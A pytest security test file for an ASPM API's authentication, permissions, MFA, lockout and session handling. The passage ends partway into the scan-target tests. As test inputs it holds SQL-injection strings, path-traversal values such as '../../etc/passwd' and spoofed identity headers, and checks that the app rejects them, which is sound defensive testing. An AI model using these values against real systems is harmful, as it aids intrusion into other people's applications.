"""MASTER-001 s56 security tests (as relayed by the coordinator). One section per item, numbered S56-01 ... S56-13.

 S56-01 anonymous access to protected endpoints      S56-08 expired session
 S56-02 viewer attempting to launch a scan           S56-09 revoked session
 S56-03 operator attempting to manage users          S56-10 unauthorized scan target / production profile violation
 S56-04 analyst changing integration credentials     S56-11 arbitrary command injection
 S56-05 invalid TOTP                                 S56-12 CSRF attempt
 S56-06 replayed recovery code                       S56-13 audit log modification attempt
 S56-07 brute-force login attempts

What is REAL here: WP3 (sessions, permissions, CSRF, audit), WP1's middleware and error handlers, WP5's real POST /scans
router and ScanService on a real state.db with the orchestrator's real validation, and (for the sweeps) the complete
combined app built by create_app(). S56-11 runs the SAME checks (assert_commands_surface_is_safe) against a reference
commands route (always) and against the real router of the combined tree (test_s56_11_real_commands_router; with
ASPM_REQUIRE_REAL_COMMANDS=1 a missing router is a failure, not a skip).
"""
import json
import re
import sqlite3
import threading
from pathlib import Path

import pyotp
import pytest
import yaml
from cryptography.fernet import Fernet
from fastapi import Depends, FastAPI
from fastapi.testclient import TestClient
from sqlalchemy import select, text
from sqlalchemy.exc import DBAPIError

from aspm_api.errors import ApiError
from aspm_api.identity import clock, sessions
from aspm_api.identity import db as dbmod
from aspm_api.identity.constants import SessionState
from aspm_api.identity.models import AuditEvent, AuthSession, ScanRequestLink, User
from aspm_api.security import current_user, require_permission
from aspm_api.security.permissions import REGISTRY

ROOT = Path(__file__).resolve().parents[4]
SPEC = yaml.safe_load((ROOT / "contracts" / "openapi.yaml").read_text())
ERRORS = json.loads((ROOT / "contracts" / "errors.json").read_text())
POLICY_CODES = set(next(e for e in ERRORS["api_errors"] if e["code"] == "SCAN_POLICY_VIOLATION")["details_codes"])
PW = "correct horse battery staple"
METHODS = ("get", "post", "put", "patch", "delete")
UNSAFE = ("post", "put", "patch", "delete")
# routes a pre-auth session (password right, MFA or password step pending) is meant to reach
PREAUTH_OK = {("get", "/auth/me"), ("post", "/auth/logout"), ("post", "/auth/mfa/verify"),
              ("post", "/auth/mfa/enroll/start"), ("post", "/auth/mfa/enroll/confirm"), ("post", "/auth/password/change")}


def contract_routes():
    for path, item in SPEC["paths"].items():
        for m in METHODS:
            if m in item:
                yield path, m, item[m]


def fill(path: str) -> str:
    return re.sub(r"\{[^}]+\}", "x", path)


def audit_rows(db, **where):
    db.expire_all()
    return [r for r in db.scalars(select(AuditEvent).order_by(AuditEvent.occurred_at))
            if all(getattr(r, k) == v for k, v in where.items())]


def error_of(r):
    return r.json()["error"]


# =====================================================================================================================
# the combined test world: WP3 + WP1 plumbing + WP5's real scans router on a real orchestrator state.db
# =====================================================================================================================

def _scan_fixtures():
    from aspm.models import Asset, Manifest, Schedule

    def manifest(name, image, profiles):
        return Manifest(name=name, image=image, profiles={
            p: {"applies_to": f, "env": e, "steps": [{"name": "scan", "args": ["{target}"]}]} for p, (f, e) in profiles.items()})

    manifests = {"nuclei": manifest("nuclei", "projectdiscovery/nuclei:v3.1.0",
                                    {"passive": ("prod_url", "prod"), "standard": ("preprod_url", "preprod")}),
                 "zap": manifest("zap", "zaproxy/zap-stable:2.14.0", {"baseline": ("preprod_url", "preprod")})}
    s_pass = dict(tool="nuclei", profile="passive", env="prod", target="prod_url", every="3d")
    s_std = dict(tool="nuclei", profile="standard", env="preprod", target="preprod_url", every="7d")
    s_zap = dict(tool="zap", profile="baseline", env="preprod", target="preprod_url", every="7d")

    def asset(i, name, tags, targets, sched, **kw):
        return Asset(id=i, name=name, product_type="Applications", kind="app", criticality="high", criticality_weight=4,
                     tags=tags, targets=targets, schedule=[Schedule(**s) for s in sched], **kw)

    assets = [
        asset(1, "billing-portal", ["scan:nuclei"], {"prod_url": "https://app.example.com", "preprod_url": "https://pre.example.com"}, [s_pass, s_std]),
        asset(2, "prod-only", ["scan:nuclei"], {"prod_url": "https://prod.example.com"}, [s_pass]),
        asset(3, "zap-noauth", ["scan:zap"], {"preprod_url": "https://zap.example.com"}, [s_zap]),
        asset(5, "paused-app", ["scan:nuclei", "scan:off"], {"prod_url": "https://paused.example.com"}, [s_pass]),
    ]
    return assets, manifests


class World:
    pass


@pytest.fixture
def world(db, settings, kit, new_browser, login_as, tmp_path, monkeypatch):
    from aspm.state import connect as orchestrator_connect
    from aspm_api.handlers import install_handlers
    from aspm_api.middleware import RequestContextMiddleware
    from aspm_api.scans import deps as scan_deps
    from aspm_api.scans.router import router as scans_router
    from aspm_api.scans.service import ScanService
    import aspm_api.identity as identity

    state_db = tmp_path / "state.db"
    orchestrator_connect(state_db).close()
    runs = tmp_path / "runs"
    runs.mkdir()
    assets, manifests = _scan_fixtures()

    def connect():
        c = sqlite3.connect(str(state_db), timeout=10)
        c.row_factory = sqlite3.Row
        return c

    audit, links = scan_deps._load_audit(), scan_deps._load_links()
    assert audit is not None and links is not None, "WP3's IF-1 seams must resolve"
    service = ScanService(connect=connect, assets=lambda: assets, manifests=lambda: manifests, audit=audit, links=links,
                          runs_dir=lambda: runs, raw_retention_days=lambda: 14)

    app = FastAPI()
    app.add_middleware(RequestContextMiddleware)
    install_handlers(app)
    app.include_router(identity.router, prefix="/api/v1")
    app.include_router(scans_router, prefix="/api/v1")
    app.dependency_overrides[scan_deps.get_scan_service] = lambda: service      # WP3's auth is NOT overridden

    Browser = type(new_browser())                      # the shared helper class; the fixture's own app lacks the scan routes
    w = World()
    w.app, w.kit, w.db, w.login_as, w.state_db = app, kit, db, login_as, state_db
    w.new_browser = lambda **kw: Browser(app, **kw)    # browsers that talk to THIS composed app
    kit.role("administrator", REGISTRY.active)
    for name in ("operator", "analyst", "viewer"):
        kit.role(name)
    w.root = kit.user("rootadmin", role="administrator")
    w.oper = kit.user("operuser", role="operator")
    w.analyst = kit.user("analystuser", role="analyst")
    w.viewer = kit.user("viewuser", role="viewer")
    w.browsers = {}

    def b(user):
        if user.username not in w.browsers:
            w.browsers[user.username] = login_as(w.new_browser(), user)
        return w.browsers[user.username]
    w.b = b

    def scan_count():
        with sqlite3.connect(str(state_db)) as c:
            return c.execute("select count(*) from scan_requests").fetchone()[0]
    w.scan_count = scan_count
    return w


# =====================================================================================================================
# S56-01 anonymous access to protected endpoints
# =====================================================================================================================

def test_s56_01_anonymous_access_on_the_composed_app(world):
    anon = world.new_browser()
    anon.get("/auth/me")
    composed = implemented(world.app)
    protected = [(p, m) for p, m, op in contract_routes() if op.get("x-access") != "public"]
    checked = 0
    for path, m in protected:
        url = fill(path)
        r = anon.req(m.upper(), url, json={} if m in UNSAFE else None, csrf=True)
        if (path, m) not in composed:
            continue                                            # not part of this composition
        checked += 1
        assert r.status_code in (401, 403), (m, path, r.status_code)
        assert error_of(r)["code"] in ("UNAUTHENTICATED", "FORBIDDEN"), (m, path, r.text)
        assert "data" not in r.json()
    assert checked >= 20


@pytest.fixture
def real_app(tmp_path, monkeypatch):
    """The complete combined app from create_app(), started through its lifespan like production."""
    from aspm_api.app import create_app
    from aspm_api.identity import migrate
    from aspm_api.identity.settings import set_settings
    from aspm_api.settings import ApiSettings
    data = tmp_path / "data"
    monkeypatch.setenv("ASPM_CONFIG", str(ROOT / "tests" / "aspm.test.yml"))
    monkeypatch.setenv("ASPM_DATA_DIR", str(data))
    monkeypatch.setenv("ASPM_IDENTITY_DB_URL", f"sqlite:///{tmp_path / 'identity.db'}")
    monkeypatch.setenv("ASPM_SECRET_KEY", "s" * 48)
    monkeypatch.setenv("ASPM_TOTP_ENCRYPTION_KEYS", Fernet.generate_key().decode())
    monkeypatch.setenv("ASPM_ARGON2_TIME_COST", "1")
    monkeypatch.setenv("ASPM_ARGON2_MEMORY_KIB", "64")
    set_settings(None)
    migrate.upgrade(f"sqlite:///{tmp_path / 'identity.db'}")
    app = create_app(ApiSettings(orchestrator_config=ROOT / "tests" / "aspm.test.yml", contracts_dir=ROOT / "contracts"))
    with TestClient(app, base_url="https://testserver", raise_server_exceptions=False) as client:
        yield app, client
    set_settings(None)


def implemented(app):
    out = set()
    for path, item in app.openapi()["paths"].items():
        for m in item:
            if m in METHODS and path.startswith("/api/v1"):
                out.add((path[len("/api/v1"):], m))
    return out


def test_s56_01_every_protected_route_of_the_real_app_refuses_anonymous_callers(real_app):
    app, client = real_app
    impl = implemented(app)
    routes = [(p, m) for p, m, op in contract_routes() if op.get("x-access") != "public" and (p, m) in impl]
    assert len(routes) >= 40, f"only {len(routes)} protected routes found"
    anon = TestClient(app, base_url="https://testserver", raise_server_exceptions=False)
    anon.get("/api/v1/auth/me")
    for path, m in routes:
        r = anon.request(m.upper(), "/api/v1" + fill(path), json={} if m in UNSAFE else None,
                         headers={"X-CSRF-Token": anon.cookies.get("aspm_csrf", "")})
        assert r.status_code == 401, (m.upper(), path, r.status_code, r.text[:200])
        assert error_of(r)["code"] == "UNAUTHENTICATED", (m, path)
    public = [(p, m) for p, m, op in contract_routes() if op.get("x-access") == "public" and (p, m) in impl]
    assert ("/auth/login", "post") in public and ("/system/health", "get") in public


def test_s56_01_garbage_credentials_are_no_better_than_none(real_app):
    app, _ = real_app
    for cookie in ("aspm_session=", "aspm_session=null", "aspm_session=' OR 1=1 --", "aspm_session=" + "A" * 5000,
                   "aspm_session=../../etc/passwd", "aspm_session=%00"):
        c = TestClient(app, base_url="https://testserver", raise_server_exceptions=False)
        r = c.get("/api/v1/assets", headers={"Cookie": cookie})
        assert r.status_code == 401 and error_of(r)["code"] == "UNAUTHENTICATED", cookie
    for h in ({"Authorization": "Bearer abc"}, {"X-API-Key": "abc"}, {"X-Forwarded-User": "admin"}, {"X-User": "root"}):
        c = TestClient(app, base_url="https://testserver", raise_server_exceptions=False)
        assert c.get("/api/v1/assets", headers=h).status_code == 401, h          # no header can stand in for a session


def test_s56_01_a_pre_auth_session_reaches_only_the_sign_in_routes(real_app):
    app, _ = real_app
    from aspm_api.identity.users import create_role, create_user
    with dbmod.get_sessionmaker()() as db:
        create_role(db, name="viewer", permissions=REGISTRY.default_roles["viewer"])
        u = create_user(db, username="halfway", display_name="H", password=PW, role_names=["viewer"])
        issued = {s: sessions.create_session(db, u, s) for s in (SessionState.MFA_REQUIRED, SessionState.MFA_ENROLLMENT_REQUIRED,
                                                                   SessionState.PASSWORD_CHANGE_REQUIRED)}
    impl = implemented(app)
    routes = [(p, m) for p, m, op in contract_routes() if op.get("x-access") != "public" and (p, m) in impl and (m, p) not in PREAUTH_OK]
    for state, iss in issued.items():
        c = TestClient(app, base_url="https://testserver", raise_server_exceptions=False)
        c.cookies.set("aspm_session", iss.token)
        c.cookies.set("aspm_csrf", iss.csrf)
        for path, m in routes:
            r = c.request(m.upper(), "/api/v1" + fill(path), json={} if m in UNSAFE else None, headers={"X-CSRF-Token": iss.csrf})
            assert r.status_code == 401 and error_of(r)["code"] == "MFA_REQUIRED", (state.value, m, path, r.status_code)
        me = c.get("/api/v1/auth/me").json()["data"]
        assert me["state"] == state.value and me["permissions"] == [] and me["roles"] == []


# =====================================================================================================================
# S56-02 viewer attempting to launch a scan   /   S56-03 operator attempting to manage users
# =====================================================================================================================

def test_s56_02_a_viewer_cannot_launch_a_scan_and_nothing_is_created(world):
    b = world.b(world.viewer)
    before = world.scan_count()
    for body in ({"asset_id": "billing-portal", "scanner": "nuclei", "profile": "standard"},
                 {"asset_id": "billing-portal", "scanner": "nuclei", "profile": "passive", "target": "https://app.example.com"},
                 {}, {"junk": 1}, None):
        r = b.post("/scans", json=body)
        assert r.status_code == 403 and error_of(r)["details"] == [{"reason": "missing_permission"}], body
    assert world.scan_count() == before
    assert not world.db.scalars(select(ScanRequestLink)).all()
    denied = audit_rows(world.db, action="authz.check", outcome="denied", resource_id="scans.launch")
    assert len(denied) == 5 and all(r.actor_username == "viewuser" for r in denied)
    assert not audit_rows(world.db, action="scan.request")                       # the scan layer never ran
    assert b.get("/scans").status_code == 200                                    # reading is allowed
    assert b.req("POST", "/scans/req-1/cancel").status_code == 403               # and cancel is not theirs either


def test_s56_02_the_denial_comes_before_any_validation_or_lookup(world):
    b = world.b(world.viewer)
    for asset in ("does-not-exist", "../../etc/passwd", "billing-portal'; DROP TABLE scan_requests;--"):
        r = b.post("/scans", json={"asset_id": asset, "scanner": "nuclei", "profile": "standard"})
        assert r.status_code == 403, asset                                       # not 404/422: nothing is revealed


MANAGE_USERS = [("POST", "/users", {"username": "intruder1", "display_name": "I", "initial_password": "another long passphrase 77", "roles": ["administrator"]}),
                ("PATCH", "/users/{u}", {"roles": ["administrator"]}), ("PATCH", "/users/{u}", {"active": False}),
                ("POST", "/users/{u}/disable", None), ("POST", "/users/{u}/mfa/reset", None),
                ("DELETE", "/users/{u}/sessions/{s}", None), ("POST", "/roles", {"name": "backdoor", "permissions": ["settings.manage"]}),
                ("PATCH", "/roles/viewer", {"name": "viewer", "permissions": sorted(REGISTRY.active)}),
                ("PATCH", "/settings", {"mfa_required": False}), ("PATCH", "/settings", {"lockout_threshold": 20})]


@pytest.mark.parametrize("who", ["oper", "analyst"])
def test_s56_03_operators_and_analysts_cannot_manage_users_roles_or_settings(world, who):
    user = world.oper if who == "oper" else world.analyst
    b = world.b(user)
    sid = world.b(world.root).get("/auth/sessions").json()["data"][0]["id"]
    for method, path, body in MANAGE_USERS:
        url = path.replace("{u}", world.viewer.id).replace("{s}", sid)
        r = b.req(method, url, json=body)
        assert r.status_code == 403 and error_of(r)["details"] == [{"reason": "missing_permission"}], (method, url, r.text)
    for path in ("/users", f"/users/{world.viewer.id}", f"/users/{world.viewer.id}/sessions", "/roles", "/permissions", "/audit", "/settings"):
        assert b.get(path).status_code == 403, path                              # not even reading
    world.db.expire_all()
    from aspm_api.identity.models import User
    assert world.db.scalar(select(User.id).where(User.username == "intruder1")) is None
    assert [r.name for r in world.db.get(User, world.viewer.id).roles] == ["viewer"]
    assert world.b(world.root).get("/settings").json()["data"]["mfa_required"] is True
    assert len(audit_rows(world.db, action="authz.check", outcome="denied")) >= len(MANAGE_USERS)


def test_s56_03_an_operator_cannot_promote_themselves_by_any_route(world):
    b = world.b(world.oper)
    for method, path, body in (("PATCH", f"/users/{world.oper.id}", {"roles": ["administrator"]}),
                               ("PATCH", f"/users/{world.oper.id}", {"roles": ["operator", "administrator"]}),
                               ("PATCH", "/roles/operator", {"name": "operator", "permissions": ["users.manage", "scans.launch"]})):
        assert b.req(method, path, json=body).status_code == 403
    world.db.expire_all()
    from aspm_api.identity.models import User
    assert [r.name for r in world.db.get(User, world.oper.id).roles] == ["operator"]
    assert b.get("/users").status_code == 403


# =====================================================================================================================
# S56-04 analyst changing integration credentials: there is no such endpoint
# =====================================================================================================================

CREDENTIAL_CANDIDATES = ["/integrations", "/integrations/dojo", "/integrations/dojo/credentials", "/integrations/dojo/secret",
                         "/integrations/dojo/token", "/integrations/dojo/check/credentials", "/settings/integrations",
                         "/settings/credentials", "/credentials", "/secrets", "/settings/secrets"]


def test_s56_04_the_contract_has_no_route_that_writes_integration_credentials():
    writes = [(m, p) for p, m, op in contract_routes() if "integrations" in p and m != "get"]
    assert writes == [("post", "/integrations/{id}/check")], writes               # a health check, not a credential change
    for p, m, op in contract_routes():                                           # and no route needs the manage permission
        assert op.get("x-permission") not in ("integrations.manage",), (m, p)
    body = SPEC["paths"]["/integrations/{id}/check"]["post"]
    assert "requestBody" not in body
    for p, item in SPEC["paths"].items():
        for m in METHODS:
            if m in item and "requestBody" in item[m]:
                schema = json.dumps(SPEC["components"]["schemas"].get(
                    item[m]["requestBody"]["content"]["application/json"]["schema"].get("$ref", "").split("/")[-1], {})).lower()
                assert not re.search(r'"(token|api_key|apikey|credential|secret|passphrase)', schema.replace("secret_b32", "")), (m, p)


def test_s56_04_the_real_app_implements_none_and_an_analyst_cannot_make_one_work(real_app):
    app, _ = real_app
    impl = implemented(app)
    assert not [(m, p) for p, m in impl if "integration" in p and m != "get" and not p.endswith("/check")]
    from aspm_api.identity.users import create_role, create_user
    with dbmod.get_sessionmaker()() as db:
        create_role(db, name="analyst", permissions=REGISTRY.default_roles["analyst"])
        u = create_user(db, username="theanalyst", display_name="A", password=PW, role_names=["analyst"])
        iss = sessions.create_session(db, u, SessionState.AUTHENTICATED)
    c = TestClient(app, base_url="https://testserver", raise_server_exceptions=False)
    c.cookies.set("aspm_session", iss.token)
    c.cookies.set("aspm_csrf", iss.csrf)
    h = {"X-CSRF-Token": iss.csrf}
    assert "integrations.manage" not in REGISTRY.default_roles["analyst"] and "settings.manage" not in REGISTRY.default_roles["analyst"]
    for path in CREDENTIAL_CANDIDATES:
        for m in ("POST", "PUT", "PATCH", "DELETE"):
            r = c.request(m, "/api/v1" + path, json={"token": "x", "api_key": "x", "password": "x"}, headers=h)
            assert r.status_code in (403, 404, 405), (m, path, r.status_code)       # never 2xx, never a 500
    assert c.patch("/api/v1/settings", json={"dojo_token": "x"}, headers=h).status_code in (403, 422)


def test_s56_04_the_settings_route_cannot_be_used_to_smuggle_credentials(world):
    admin = world.b(world.root)                                                   # even the administrator
    for key in ("dojo_token", "DOJO_TOKEN", "dt_token", "wazuh_pass", "api_key", "integrations", "credentials", "secret_key"):
        assert admin.req("PATCH", "/settings", json={key: "x"}).status_code == 422, key
    assert set(admin.get("/settings").json()["data"]) == {"session_idle_minutes", "session_absolute_hours", "mfa_required",
                                                          "password_min_length", "lockout_threshold", "lockout_minutes",
                                                          "audit_retention_days"}


# =====================================================================================================================
# S56-05 invalid TOTP   /   S56-06 replayed recovery code   /   S56-07 brute force
# =====================================================================================================================

@pytest.fixture
def enrolled(world, fake_clock):
    """oper is enrolled: returns (user, totp_secret, recovery_codes)."""
    done, secret, codes = world.kit.enroll(world.oper)
    fake_clock.advance(31)
    return world.oper, secret, codes


def start_login(world, username):
    b = world.new_browser()
    b.get("/auth/me")
    r = b.post("/auth/login", {"username": username, "password": PW})
    assert r.status_code == 200 and r.json()["data"] == {"state": "mfa_required"}
    return b


def test_s56_05_invalid_totp_codes_never_authenticate(world, enrolled, fake_clock):
    user, secret, _ = enrolled
    b = start_login(world, user.username)
    totp = pyotp.TOTP(secret)
    other = pyotp.random_base32()
    wrong = [pyotp.TOTP(other).now(), totp.at(clock.now().timestamp() - 90), totp.at(clock.now().timestamp() + 90), "000000", "123456"]
    for code in wrong[:4]:
        r = b.post("/auth/mfa/verify", {"code": code})
        assert r.status_code == 401 and error_of(r)["code"] == "UNAUTHENTICATED" and error_of(r)["message"] == "Invalid verification code.", code
        assert b.get("/auth/me").json()["data"]["state"] == "mfa_required"
        assert b.get("/scans").status_code == 401 and error_of(b.get("/scans"))["code"] == "MFA_REQUIRED"
    for malformed in ("", "12345", "1234567", "abcdef", "12 3456", "١٢٣٤٥٦", "123456\n", None, 123456, [123456], {"a": 1}):
        r = b.post("/auth/mfa/verify", {"code": malformed})
        assert r.status_code == 422, repr(malformed)                              # rejected before any comparison
    rows = audit_rows(world.db, action="auth.mfa.verify", outcome="failure")
    assert len(rows) == 4 and all(r.metadata_["reason"] == "invalid_code" for r in rows)
    blob = json.dumps([r.metadata_ for r in rows]) + "".join(str(r.resource_id) for r in rows)
    assert all(c not in blob for c in wrong) and secret not in blob


def test_s56_05_five_wrong_codes_lock_the_account_even_for_the_right_code(world, enrolled):
    user, secret, _ = enrolled
    b = start_login(world, user.username)
    for _ in range(5):
        assert b.post("/auth/mfa/verify", {"code": "000000"}).status_code == 401
    r = b.post("/auth/mfa/verify", {"code": pyotp.TOTP(secret).at(clock.now())})
    assert r.status_code == 429 and error_of(r)["code"] == "RATE_LIMITED" and int(r.headers["Retry-After"]) > 0
    assert b.get("/auth/me").json()["data"]["state"] == "mfa_required"
    fresh = world.new_browser()
    fresh.get("/auth/me")
    assert fresh.post("/auth/login", {"username": user.username, "password": PW}).status_code == 429      # no restart trick


def test_s56_05_a_valid_totp_cannot_be_used_twice(world, enrolled, fake_clock):
    user, secret, _ = enrolled
    code = pyotp.TOTP(secret).at(clock.now())                                      # the app runs on the fake clock
    assert start_login(world, user.username).post("/auth/mfa/verify", {"code": code}).status_code == 200
    assert start_login(world, user.username).post("/auth/mfa/verify", {"code": code}).status_code == 401


def test_s56_05_a_totp_secret_is_never_shown_after_enrolment(world, enrolled):
    user, secret, _ = enrolled
    b = world.b(world.root)
    blobs = [b.get(f"/users/{user.id}").text, b.get("/users").text, b.get("/audit?page_size=100").text]
    r = world.new_browser()
    r.get("/auth/me")
    r.post("/auth/login", {"username": user.username, "password": PW})
    blobs.append(r.get("/auth/me").text)
    assert r.post("/auth/mfa/enroll/start").status_code in (403, 409)
    assert all(secret not in x for x in blobs)
    row = world.db.execute(text("SELECT secret_enc FROM mfa_secrets")).scalars().first()
    assert secret not in row


def test_s56_06_a_recovery_code_works_exactly_once(world, enrolled, fake_clock):
    user, _, codes = enrolled
    assert start_login(world, user.username).post("/auth/mfa/verify", {"recovery_code": codes[0]}).json()["data"] == {"state": "authenticated"}
    for variant in (codes[0], codes[0].lower(), codes[0].replace("-", ""), " " + codes[0] + " "):
        r = start_login(world, user.username).post("/auth/mfa/verify", {"recovery_code": variant})
        assert r.status_code == 401, variant                                      # formatting does not make it new again
    assert start_login(world, user.username).post("/auth/mfa/verify", {"recovery_code": codes[1]}).status_code == 200
    rows = audit_rows(world.db, action="auth.mfa.verify", outcome="success")
    assert [r.metadata_["unused_codes_left"] for r in rows if r.metadata_.get("method") == "recovery"] == [9, 8]
    assert all(c not in json.dumps([r.metadata_ for r in audit_rows(world.db)]) for c in codes)


def test_s56_06_a_recovery_code_of_another_user_is_useless(world, enrolled, fake_clock):
    user, _, codes = enrolled
    done, _, other_codes = world.kit.enroll(world.analyst)
    fake_clock.advance(31)
    b = start_login(world, user.username)
    assert b.post("/auth/mfa/verify", {"recovery_code": other_codes[0]}).status_code == 401
    assert b.post("/auth/mfa/verify", {"recovery_code": "AAAAA-BBBBB"}).status_code == 401
    assert b.post("/auth/mfa/verify", {"recovery_code": "x" * 500}).status_code == 422


def test_s56_06_two_simultaneous_uses_of_one_code_let_exactly_one_through(world, enrolled, fake_clock):
    from aspm_api.identity import auth_service
    user, _, codes = enrolled
    rows = []
    for _ in range(4):
        out = auth_service.login(world.db, username=user.username, password=PW, source_ip="203.0.113.9")
        rows.append(world.db.get(AuthSession, out.session_id))
    results, barrier = [], threading.Barrier(4)

    def attempt(row_id):
        with dbmod.get_sessionmaker()() as db:
            row = db.get(AuthSession, row_id)
            barrier.wait(timeout=10)
            try:
                auth_service.verify_mfa(db, row, recovery_code=codes[2], source_ip="203.0.113.9")
                results.append("ok")
            except ApiError as e:
                results.append(e.code)
    ts = [threading.Thread(target=attempt, args=(r.id,)) for r in rows]
    [t.start() for t in ts]
    [t.join(30) for t in ts]
    assert results.count("ok") == 1, results


def test_s56_07_brute_force_on_one_account_is_stopped_and_stays_stopped(world, fake_clock):
    b = world.new_browser()
    b.get("/auth/me")
    codes = [b.post("/auth/login", {"username": "viewuser", "password": f"guess number {i} aaaa"}).status_code for i in range(8)]
    assert codes == [401] * 5 + [429] * 3
    r = b.post("/auth/login", {"username": "viewuser", "password": PW})           # the RIGHT password, during the lock
    assert r.status_code == 429 and r.headers["Retry-After"] == "900" and not b.session_cookie
    fake_clock.advance(899)
    assert b.post("/auth/login", {"username": "viewuser", "password": PW}).status_code == 429
    fake_clock.advance(2)
    assert b.post("/auth/login", {"username": "viewuser", "password": PW}).status_code == 200


def test_s56_07_a_spray_over_many_accounts_from_one_address_is_stopped(world):
    b = world.new_browser()
    b.get("/auth/me")
    results = [b.post("/auth/login", {"username": f"victim{i:02d}", "password": "Password123456!"}).status_code for i in range(25)]
    assert results[:20] == [401] * 20 and set(results[20:]) == {429}
    assert b.post("/auth/login", {"username": "viewuser", "password": PW}).status_code == 429       # even a real account


def test_s56_07_unknown_accounts_lock_exactly_like_real_ones(world):
    shapes = []
    for name in ("viewuser", "ghostuser"):
        b = world.new_browser()
        b.get("/auth/me")
        shapes.append([(r.status_code, r.headers.get("Retry-After")) for r in
                       (b.post("/auth/login", {"username": name, "password": "wrong wrong wrong!!"}) for _ in range(7))])
    assert shapes[0] == shapes[1]


def test_s56_07_the_failures_are_audited_without_the_guesses(world, fake_clock):
    b = world.new_browser()
    b.get("/auth/me")
    for i in range(7):
        b.post("/auth/login", {"username": "viewuser", "password": f"secret guess {i} zzzz"})
    fake_clock.advance(15 * 60 + 1)
    world.b(world.root).get("/audit")                                              # reading closes the finished window
    rows = audit_rows(world.db, action="auth.login", outcome="failure")
    assert sum(1 for r in rows if r.metadata_["reason"] == "invalid_credentials") == 5
    assert [r.metadata_["attempts"] for r in rows if r.metadata_["reason"] == "locked_out"] == [2]
    assert "secret guess" not in json.dumps([r.metadata_ for r in rows])


# =====================================================================================================================
# S56-08 expired session   /   S56-09 revoked session
# =====================================================================================================================

def test_s56_08_idle_sessions_expire_and_activity_keeps_them_alive(world, fake_clock):
    b = world.b(world.oper)
    fake_clock.advance(29 * 60)
    assert b.get("/scans").status_code == 200
    fake_clock.advance(29 * 60)
    assert b.get("/scans").status_code == 200
    fake_clock.advance(31 * 60)
    r = b.get("/scans")
    assert r.status_code == 401 and error_of(r)["code"] == "UNAUTHENTICATED"
    assert b.get("/auth/me").status_code == 401 and b.post("/scans", json={}).status_code == 401


def test_s56_08_the_absolute_limit_ends_even_a_busy_session(world, fake_clock):
    b = world.b(world.oper)
    for _ in range(24):
        fake_clock.advance(29 * 60)
        assert b.get("/scans").status_code == 200
    fake_clock.advance(29 * 60)
    assert b.get("/scans").status_code == 401


def test_s56_08_a_half_finished_login_expires_in_ten_minutes(world, fake_clock):
    b = world.new_browser()
    b.get("/auth/me")
    b.post("/auth/login", {"username": "viewuser", "password": PW})
    assert b.get("/auth/me").json()["data"]["state"] == "mfa_enrollment_required"
    fake_clock.advance(11 * 60)
    assert b.get("/auth/me").status_code == 401
    assert b.post("/auth/mfa/enroll/start").status_code == 401


def test_s56_08_an_expired_session_cannot_be_revived_by_the_csrf_cookie_or_a_new_login_page(world, fake_clock):
    b = world.b(world.oper)
    old_cookie, old_csrf = b.session_cookie, b.csrf
    fake_clock.advance(31 * 60)
    assert b.post("/auth/logout").status_code == 401
    fresh = world.new_browser()
    fresh.c.cookies.set("aspm_session", old_cookie)
    fresh.c.cookies.set("aspm_csrf", old_csrf)
    assert fresh.get("/scans").status_code == 401


def test_s56_08_the_lifetimes_follow_the_settings(world, fake_clock):
    assert world.b(world.root).req("PATCH", "/settings", json={"session_idle_minutes": 5}).status_code == 200
    b = world.b(world.oper)
    fake_clock.advance(4 * 60)
    assert b.get("/scans").status_code == 200
    fake_clock.advance(6 * 60)
    assert b.get("/scans").status_code == 401


def test_s56_09_logout_revokes_the_session_for_good(world):
    b = world.b(world.oper)
    cookie, csrf = b.session_cookie, b.csrf
    assert b.post("/auth/logout").status_code == 204
    again = world.new_browser()
    again.c.cookies.set("aspm_session", cookie)
    again.c.cookies.set("aspm_csrf", csrf)
    assert again.get("/scans").status_code == 401 and again.get("/auth/me").status_code == 401
    assert again.post("/auth/logout").status_code == 401
    row = world.db.scalar(select(AuthSession).where(AuthSession.token_hash == sessions.hash_token(cookie)))
    assert row.revoked_at is not None and row.revoked_reason == "logout"


def test_s56_09_an_administrator_revokes_a_session_and_it_dies_at_once(world):
    victim = world.b(world.oper)
    sid = world.b(world.root).get(f"/users/{world.oper.id}/sessions").json()["data"][0]["id"]
    assert victim.get("/scans").status_code == 200
    assert world.b(world.root).req("DELETE", f"/users/{world.oper.id}/sessions/{sid}").status_code == 204
    assert victim.get("/scans").status_code == 401 and victim.post("/scans", json={}).status_code == 401


def test_s56_09_a_user_revokes_their_own_other_session(world):
    first, second = world.b(world.oper), world.new_browser()
    world.login_as(second, world.oper)
    rows = first.get("/auth/sessions").json()["data"]
    assert len(rows) == 2
    other = next(r for r in rows if not r["current"])
    assert first.req("DELETE", f"/auth/sessions/{other['id']}").status_code == 204
    assert second.get("/scans").status_code == 401 and first.get("/scans").status_code == 200


def test_s56_09_disabling_a_user_and_changing_a_password_kill_their_sessions(world, fake_clock):
    a, b = world.b(world.oper), world.b(world.viewer)
    assert world.b(world.root).post(f"/users/{world.oper.id}/disable").status_code == 200
    assert a.get("/scans").status_code == 401
    spare = world.new_browser()
    world.login_as(spare, world.viewer)
    r = b.post("/auth/password/change", {"current_password": PW, "new_password": "a brand new passphrase 12"})
    assert r.status_code == 200
    assert spare.get("/scans").status_code == 401                                  # the other session of that user died
    assert b.get("/scans").status_code == 200                                      # the one that changed it lives on


def test_s56_09_a_revoked_token_is_not_revived_when_the_user_signs_in_again(world, fake_clock):
    user = world.oper
    b = world.b(user)
    dead_cookie, dead_csrf = b.session_cookie, b.csrf
    b.post("/auth/logout")
    fake_clock.advance(31)
    again = world.new_browser()
    again.get("/auth/me")
    again.post("/auth/login", {"username": user.username, "password": PW})
    stale = world.new_browser()
    stale.c.cookies.set("aspm_session", dead_cookie)
    stale.c.cookies.set("aspm_csrf", dead_csrf)
    assert stale.get("/scans").status_code == 401


def test_s56_09_only_a_hash_of_the_session_cookie_is_stored(world):
    b = world.b(world.oper)
    dump = json.dumps([[str(v) for v in row] for row in world.db.execute(text("SELECT * FROM sessions")).all()])
    assert b.session_cookie not in dump and b.csrf not in dump


# =====================================================================================================================
# S56-10 unauthorized scan target and production profile violation (WP5 owns the rule; WP3's 403 / the 422 path)
# =====================================================================================================================

def launch(b, **body):
    return b.post("/scans", json=body)


def test_s56_10_an_authorised_launch_works_and_is_attributed_to_the_user(world):
    r = launch(world.b(world.oper), asset_id="billing-portal", scanner="nuclei", profile="standard")
    assert r.status_code == 202, r.text
    scan = r.json()["data"]
    link = world.db.scalar(select(ScanRequestLink).where(ScanRequestLink.scan_id == scan["id"]))
    assert link is not None and link.user_id == world.oper.id and link.api_request_id == r.json()["meta"]["request_id"]
    (row,) = audit_rows(world.db, action="scan.request", outcome="success")
